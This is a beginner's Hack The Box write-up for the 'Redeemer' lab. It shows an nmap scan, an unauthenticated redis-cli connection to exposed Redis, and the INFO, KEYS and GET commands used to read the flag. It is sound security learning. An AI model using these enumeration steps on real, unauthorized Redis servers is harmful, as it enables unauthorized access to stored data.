# 🔐 Hack The Box – Redeemer Write-up

**Machine:** Redeemer  
**Platform:** Hack The Box  
**Difficulty:** Easy  
**Category:** Redis / Enumeration  
**Prepared by:** Ajay M

## 🎯 Introduction

Redeemer is an easy-level machine on Hack The Box that focuses on Redis enumeration.

In this machine, I learned how to identify an exposed Redis service, connect to it remotely using `redis-cli`, enumerate available databases, retrieve stored keys, and capture the flag.

## 🔍 1. Enumeration

First, I connected to the Hack The Box VPN using the OpenVPN configuration file.

```bash
sudo openvpn your-file.ovpn
```

After establishing the VPN connection, I checked connectivity with the target machine.

```bash
ping <TARGET_IP>
```

Next, I performed an Nmap scan to identify open ports and running services.

```bash
nmap -sV <TARGET_IP>
```

**Result:**

- Port `6379` – Redis

Redis was running on its default port, so I decided to investigate the service further.

## 🗄️ 2. Understanding Redis

Redis (Remote Dictionary Server) is an open-source, in-memory key-value database.

It is commonly used for:
- Caching frequently accessed data.
- Fast data retrieval.
- Database management.
- Message brokering.

## 🔌 3. Connecting to Redis

First, I installed the Redis command-line tools.

```bash
sudo apt install redis-tools
```

Then, I connected to the target Redis server.

```bash
redis-cli -h <TARGET_IP>
```

After a successful connection, I received the Redis command prompt.

## 📂 4. Enumerating Redis

I used the `INFO` command to retrieve information about the Redis server.

```redis
INFO
```

Next, I checked the available databases and selected database 0.

```redis
SELECT 0
```

To list all available keys in the database, I executed:

```redis
KEYS *
```

The command revealed the stored key.

## 🚩 5. Retrieving the Flag

After identifying the key, I used the `GET` command to retrieve its stored value.

```redis
GET <KEY>
```

The Redis server returned the flag successfully.

<badge color="success">Machine Completed</badge>

## 📚 6. What I Learned

Through this machine, I learned:

- How to connect to the Hack The Box VPN.
- How to perform service enumeration using Nmap.
- How to identify Redis running on port 6379.
- How to connect to Redis using `redis-cli`.
- How to enumerate Redis databases and keys.
- How to retrieve stored values and capture a flag.

## 🛠️ Tools Used

- Kali Linux
- OpenVPN
- Nmap
- Redis CLI

## 🏁 Conclusion

Successfully completed the Redeemer machine on Hack The Box.

https://labs.hackthebox.com/achievement/machine/2309631/472
<img width="1172" height="747" alt="image" src="https://github.com/user-attachments/assets/195bcd38-681c-463d-a959-4c18b1e3b0c4" />

<img width="1085" height="640" alt="image" src="https://github.com/user-attachments/assets/ed103278-f526-42d4-8b81-d376daf35a30" />
<img width="1102" height="637" alt="image" src="https://github.com/user-attachments/assets/68c070b3-13a8-4e12-8a75-f33cf5c57d33" />
<img width="1121" height="662" alt="image" src="https://github.com/user-attachments/assets/a56d20ef-03e0-4be4-91db-440397758d34" />

<img width="1022" height="621" alt="image" src="https://github.com/user-attachments/assets/b9b114e9-3587-4367-bf23-3c514ff6a8f9" />
<img width="851" height="495" alt="image" src="https://github.com/user-attachments/assets/ca8ace74-affb-4f3b-af5f-501db02d14c7" />





This challenge helped me understand Redis enumeration and the security risks of exposing database services without proper authentication.

**Another step forward in my cybersecurity learning journey!** 🔐
